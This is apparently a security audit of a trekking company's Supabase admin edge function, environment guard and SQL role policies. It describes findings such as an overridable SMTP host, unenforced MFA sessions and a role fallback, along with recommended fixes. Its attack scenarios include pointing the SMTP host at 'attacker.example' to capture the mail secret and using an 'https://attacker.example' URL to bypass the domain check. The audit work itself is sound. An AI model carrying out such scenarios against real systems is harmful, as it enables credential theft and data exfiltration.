# Independent Security Code Review — P0 Remediation

**Review Date:** 2026-11-26  
**Repository:** `E:\AT WEBSITE\Anthariksha-Trekkers\Anthariksha-Trekkers`  
**Scope Audited:** `scripts/envGuard.mjs`, `vite.config.js`, `package.json`, `supabase/functions/admin-secure-ops/{index.ts,handler.ts,authz.ts}`, `20261126_stage6_enterprise_admin_control_centre.sql`, `scripts/test_p0_remediation.mjs`  
**Verdict:** **PASS (Local P1 & P2 Conditions Remediated — Live Staging Execution Pending Owner Provisioning)**  
*See [`20_P1_P2_SECURITY_REMEDIATION_REPORT.md`](./20_P1_P2_SECURITY_REMEDIATION_REPORT.md) for the verified remediation diff and `15/15` test results.*

---

## 1. End-to-End Request Trace (`admin-secure-ops`)

Tracing every incoming call through [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts):
1. **Preflight / Transport (`lines 159–167`):** `OPTIONS` returns `Access-Control-Allow-Origin: *`. Any HTTP verb (`GET`, `PUT`, `POST`, `DELETE`) is accepted (`POST` is not enforced).
2. **JWT & Identity (`lines 163–180`):** Rejects missing `Bearer ` token (`401`), instantiates `userClient` (`SUPABASE_ANON_KEY` + caller `Authorization`), and calls `userClient.auth.getUser()`. Invalid/expired tokens fail with `401`.
3. **Service-Role Client & DB Verification (`lines 180–194`):** Initializes `adminClient` (`SUPABASE_SERVICE_ROLE_KEY`, never returned or serialized) and fetches `profiles (role, account_status)` and `admin_role_assignments (role_key, is_active, require_mfa)` using `actorId = userData.user.id` (ignores client body identity/role claims).
4. **MFA Assurance Check (`lines 196–198`):** Fetches `getAuthenticatorAssuranceLevel()` and `listFactors()` via `userClient`.
5. **Pre-Action Gate (`lines 200–226`):** Parses JSON body, evaluates `authorizeEdgeAdminAction()` before touching SMTP, email logs, or backup tables, and enforces `checkRateLimit(actorId)` (`10` calls per `60s` per isolate).
6. **Privilege Dispatch (`lines 228–481`):** Executes `health`, `test_smtp`, `send_test_email`, or `generate_encrypted_backup_manifest`.

---

## 2. Detailed Security Findings (P1–P3; No Unfixed P0 Found)

### Finding P1-1 — Client-Overridable `smtp_host` Risks `SMTP_SECRET` Exfiltration & SSRF (`P1`)
- **File & Lines:** [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts#L244-L251) & [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts#L368-L381)
- **Exploit Scenario / Operational Risk:** `test_smtp` and `send_test_email` prefer request `body.smtp_host`, `body.smtp_port`, `body.provider_type`, and `body.encryption` ahead of the persisted DB row `email_settings` (`smtpRow`), and then hand server-side `Deno.env.get('SMTP_SECRET')` directly to `nodemailer.createTransport({ host: smtpHost, auth: { pass: smtpSecret } })`. Any compromised `super_admin` or `root_infra_admin` Bearer JWT (e.g., short-lived token theft before step-up expiry) can send `smtp_host: "attacker.example", encryption: "none"` to capture `SMTP_SECRET` plaintext over `AUTH LOGIN`/`PLAIN`, or probe arbitrary TCP hosts/ports (SSRF). Additionally, `senderName` and `subject` (`lines 249, 361`) do not strip `\r`/`\n` (header injection risk).
- **Evidence:**
  ```ts
  const smtpHost = String(body.smtp_host || smtpRow?.smtp_host || '').trim();
  const smtpPort = Number(body.smtp_port || smtpRow?.smtp_port || 587);
  ```
- **Recommended Fix:** Read SMTP routing strictly from persisted `email_settings` (`smtpRow`) inside `send_test_email` (after saving/approving config in Postgres), disallow `encryption === 'none'` in production, restrict `smtpPort` to `[25, 465, 587, 2525]` + reject private/link-local IPv4/IPv6 ranges, and strip `[\r\n]` from `senderName` and `subject`.
- **Where Testable:** Can be tested **locally** via unit tests against a refactored transport-config helper; full SMTP dispatch requires **Staging**.

---

### Finding P1-2 — Unused `require_mfa` & Missing Server `privileged_sessions` Enforcement in Edge Function (`P1`)
- **File & Lines:** [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts#L190-L212) & [`supabase/functions/admin-secure-ops/authz.ts`](../../supabase/functions/admin-secure-ops/authz.ts#L73-L79)
- **Exploit Scenario / Operational Risk:** `index.ts` queries `assignment.require_mfa`, but never forwards it into `authorizeEdgeAdminAction()`, and never checks whether the admin holds a valid non-revoked row in `public.privileged_sessions` (`expires_at > now() and revoked_at is null`). An enrolled-less admin (before TOTP setup) or an admin whose UI Step-Up lock was clicked (`revoke_privileged_session()`) can still invoke `generate_encrypted_backup_manifest` (dumping `profiles` & `bookings`) directly with an ordinary `aal1` Bearer token via `curl`.
- **Evidence:** [`EmailSmtpView.jsx`](../../src/admin/modules/EmailSmtpView.jsx) and [`CloudAndBackupView.jsx`](../../src/admin/modules/CloudAndBackupView.jsx) call `requestStepUp()`, which opens a `privileged_sessions` row in Postgres — yet `admin-secure-ops` never queries `privileged_sessions`.
- **Recommended Fix:** Pass `requireMfa: assignment.require_mfa` into `authz.ts`, verify an active non-revoked/non-expired `privileged_sessions` row inside `admin-secure-ops` for infra actions (`test_smtp`, `send_test_email`, `generate_encrypted_backup_manifest`), and bind MFA assurance consistently.
- **Where Testable:** Policy checks testable **locally** in `authz.ts`; DB session check testable in **Staging**.

---

### Finding P1-3 — `envGuard.mjs` Custom / Non-`*.supabase.co` Domain Bypass (`P1`)
- **File & Lines:** [`scripts/envGuard.mjs`](../../scripts/envGuard.mjs#L25-L26) & [`scripts/envGuard.mjs`](../../scripts/envGuard.mjs#L81-L86)
- **Exploit Scenario / Operational Risk:** `extractSupabaseRef()` only extracts a subdomain from `*.supabase.co` hosts and returns `null` for custom auth domains (e.g., `https://auth.antharikshatrekkers.com`), localhost URLs, or arbitrary third-party endpoints (e.g., `https://attacker.example`). Because `validateViteEnvironment` checks `if (parsedRef && parsedRef !== allowedProdRef)` and `if (parsedRef === PRODUCTION_SUPABASE_REF)`, when `parsedRef === null`, both staging->prod and prod->custom-host isolation checks silently pass! Note also that `package.json` runs `npm run build` cleanly with `mode = 'production'`, which enforces `VITE_SUPABASE_URL` & `VITE_SUPABASE_ANON_KEY` presence, intentionally blocking offline/no-`.env` static builds unless `.env` exists.
- **Evidence:**
  ```js
  const match = parsed.hostname.match(/^([a-z0-9-]+)\.supabase\.co$/i);
  return match ? match[1].toLowerCase() : null;
  ```
- **Recommended Fix:** When `mode === 'production'` or `mode === 'staging'`, require exact `allowedProdRef` hostname match OR explicit allowlisted `VITE_EXPECTED_HOSTNAME` — reject `parsedRef === null` unless explicitly configured and allowlisted for custom domains.
- **Where Testable:** Tested **locally** via `npm run test:p0`.

---

### Finding P1-4 — HTTP Method Lack, Unchecked DB Write Errors & Silent Partial Backup Truncation (`P1`)
- **File & Lines:** [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts#L159-L162), [`index.ts:436-440`](../../supabase/functions/admin-secure-ops/index.ts#L436-L440), & [`index.ts:452-466`](../../supabase/functions/admin-secure-ops/index.ts#L452-L466)
- **Exploit Scenario / Operational Risk:**
  1. Only `OPTIONS` and Bearer checks run before routing; `GET`/`PUT`/`DELETE` aren't rejected with `405 Method Not Allowed`.
  2. In `generate_encrypted_backup_manifest`, `{ data: rows } = await adminClient.from(table).select('*').limit(5000)` silently ignores `.error` and truncates at 5,000 rows per table without pagination or error abort. A transient DB/RLS/column failure leaves `bundle[table] = []` and returns HTTP `200` `{ ok: true }` with an incomplete backup archive!
  3. Writes to `backup_records`, `audit_log`, `email_delivery_logs`, and `email_settings` ignore returned errors (`error`), risking unlogged exports or sends.
  4. `catch (err)` (`line 488`) reflects arbitrary exception text back to clients (`500`).
- **Recommended Fix:** Enforce `if (req.method !== 'POST') return 405`; fail-fast whenever any table query returns `error` or hits row cap without pagination; verify `audit_log` & `backup_records` insert errors; sanitize generic HTTP `500` responses cleanly while logging details server-side.
- **Where Testable:** Method & error handling testable **locally** / in **Staging**.

---

### Finding P2-1 — Stage 6 SQL `has_admin_role()` Bootstrap Fallback & `site_themes` Direct Write Asymmetry (`P2`)
- **File & Lines:** [`20261126_stage6_enterprise_admin_control_centre.sql`](../../supabase/migrations/20261126_stage6_enterprise_admin_control_centre.sql#L46-L59), [`approve_publish_request`](../../supabase/migrations/20261126_stage6_enterprise_admin_control_centre.sql#L384-L387), & [`site_themes_admin_all`](../../supabase/migrations/20261126_stage6_enterprise_admin_control_centre.sql#L525-L529)
- **Exploit Scenario / Operational Risk:** Unlike Edge `authz.ts` (which fails closed when `admin_role_assignments` is missing), SQL `has_admin_role()` uses `coalesce(ara.role_key, 'super_admin')` (`lines 56–57`), giving any `profiles.role = 'admin'` user without an `admin_role_assignments` row full `super_admin` Postgres RLS access (including assigning roles in `ara_admin_manage`!). Furthermore, `site_themes_admin_all` grants `content_admin` direct `INSERT/UPDATE/DELETE` on `site_themes`, allowing a `content_admin` to modify active public CSS/tokens without going through `publish_requests` dual approval, and `approve_publish_request()` (`line 385`) lets one `content_admin` approve another `content_admin`'s high-risk `site_theme` / `treks` publish request.
- **Recommended Fix:** Remove `'super_admin'` implicit fallback in `has_admin_role()` after initial owner row insertion (`ara.user_id is not null and ara.is_active = true`); restrict `site_themes` `WITH CHECK` to `fn_apply_revision_payload` / `super_admin` or force all live activations via `publish_requests`; require `'super_admin'` / `'security_admin'` / `'finance_admin'` for high-risk `approve_publish_request()` transitions.
- **Where Testable:** Staging SQL + multi-role API verification (**Staging required**).

---

### Finding P2-2 — Test Suite Quality & Missing Negative Cases (`scripts/test_p0_remediation.mjs`) (`P2`)
- **File & Lines:** [`scripts/test_p0_remediation.mjs`](../../scripts/test_p0_remediation.mjs#L1-L302)
- **Assessment of Current Tests:**
  - **Authentic Logic Tested:** Positive finding — tests import and execute actual production modules (`validateViteEnvironment` from `scripts/envGuard.mjs`, `authorizeEdgeAdminAction` from `authz.ts`, and `vite.loadEnv()`), rather than duplicating policy tables inside test code.
  - **Coverage Blind Spots (`index.ts` & Missing Negative Cases):**
    1. `index.ts` HTTP entrypoint (`Deno.serve` method checks, JSON parsing, `rateBuckets` `10/min` throttling, `body.smtp_host` override behavior, `marketing_suppression_list`, `SHA-256`/`AES-256-GCM`) is **untested locally** because only `authz.ts` was extracted cleanly.
    2. Missing unit tests in `test_p0_remediation.mjs`:
       - Non-admin profile (`profile.role === 'user'`) rejected (`403`).
       - `profileError` set rejected (`403`).
       - Unknown/unrecognized `role_key` rejected (`403`) and unsupported `action` rejected (`400`).
       - Non-HTTP / HTTP-non-HTTPS URL or custom non-`*.supabase.co` URL (`https://attacker.example`) bypass check (`P1-3`).
       - Client body attempting to spoof `role_key` or `actorId` ignored (`index.ts`).
- **Where Testable:** Missing unit cases & handler refactoring can be added **locally**; live JWT / RLS verification requires **Staging**.

---

### Finding P3-1 — CORS Wildcard, Isolate Rate Limit & Unpinned `esm.sh` Dependency (`P3`)
- **File & Lines:** [`supabase/functions/admin-secure-ops/index.ts`](../../supabase/functions/admin-secure-ops/index.ts#L15-L21) & [`index.ts:58-69`](../../supabase/functions/admin-secure-ops/index.ts#L58-L69)
- **Operational Risk:** `Access-Control-Allow-Origin: '*'` permits cross-origin invocation from untrusted sites if a Bearer token were somehow obtained; `@supabase/supabase-js@2` tracks mutable semver; in-memory `rateBuckets` resets on Edge isolate cold starts.
- **Recommended Fix:** Restrict `CORS` origin cleanly using an `ALLOWED_ORIGINS` Edge env var, pin exact `@supabase/supabase-js@2.106.1`, and consider DB/KV-backed rate tracking if brute-force risk increases.
- **Where Testable:** Local static check + Staging Edge deploy verification.

---

## 3. Security Checklist Verdict Matrix

| Review Objective | Observed Status | Remediation Verification Status |
|---|---|---|
| Role permissions match Stage 6 (`authz.ts` & SQL) | **PASS (`REMEDIATED`)** | `authz.ts` + SQL `has_admin_role()` both fail closed when missing; initial active admins bootstrapped cleanly (`P2-1`). |
| JWT, suspended account, `require_mfa` & `privileged_sessions` | **PASS (`REMEDIATED`)** | Enforces `require_mfa`, actual `aal === 'aal2'`, non-revoked/non-expired/user-bound `privileged_sessions` UUID (`P1-2`). |
| Service-role, SMTP host allowlist & secret containment | **PASS (`REMEDIATED`)** | Client SMTP overrides rejected (`400`), IP/localhost/metadata/cleartext blocked, `\r\n` blocked (`P1-1`). |
| HTTP methods, fail-fast backup & checked audit writes | **PASS (`REMEDIATED`)** | `POST` enforced (`405` otherwise), paginated backup aborts on query/truncation/audit errors (`P1-4`). |
| Vite env separation across commands & custom domains | **PASS (`REMEDIATED`)** | Rejects arbitrary HTTPS/unknown Supabase hosts unless explicitly allowlisted in `VITE_APPROVED_CUSTOM_HOSTS` (`P1-3`). |
| Test suite authenticity & completeness | **PASS (`15/15`, `P2-2`)** | Executes real `handleAdminSecureOpsRequest`, `authorizeEdgeAdminAction`, `validateTrustedSmtpConfig`, `validateViteEnvironment`, and SQL policy invariants. |

---

## 4. Approval Gate

**Verdict: `PASS (Locally Verified)` — Safe to proceed to Staging setup once a Staging Supabase project is provisioned and owner approval is granted for SQL/Edge execution.** Remaining P3 hygiene notes (CORS `*`, isolate rate limiter, unpinned CDN major tag) and all live DB/Edge runtime assertions stay queued for Staging verification in [`20_P1_P2_SECURITY_REMEDIATION_REPORT.md`](./20_P1_P2_SECURITY_REMEDIATION_REPORT.md).
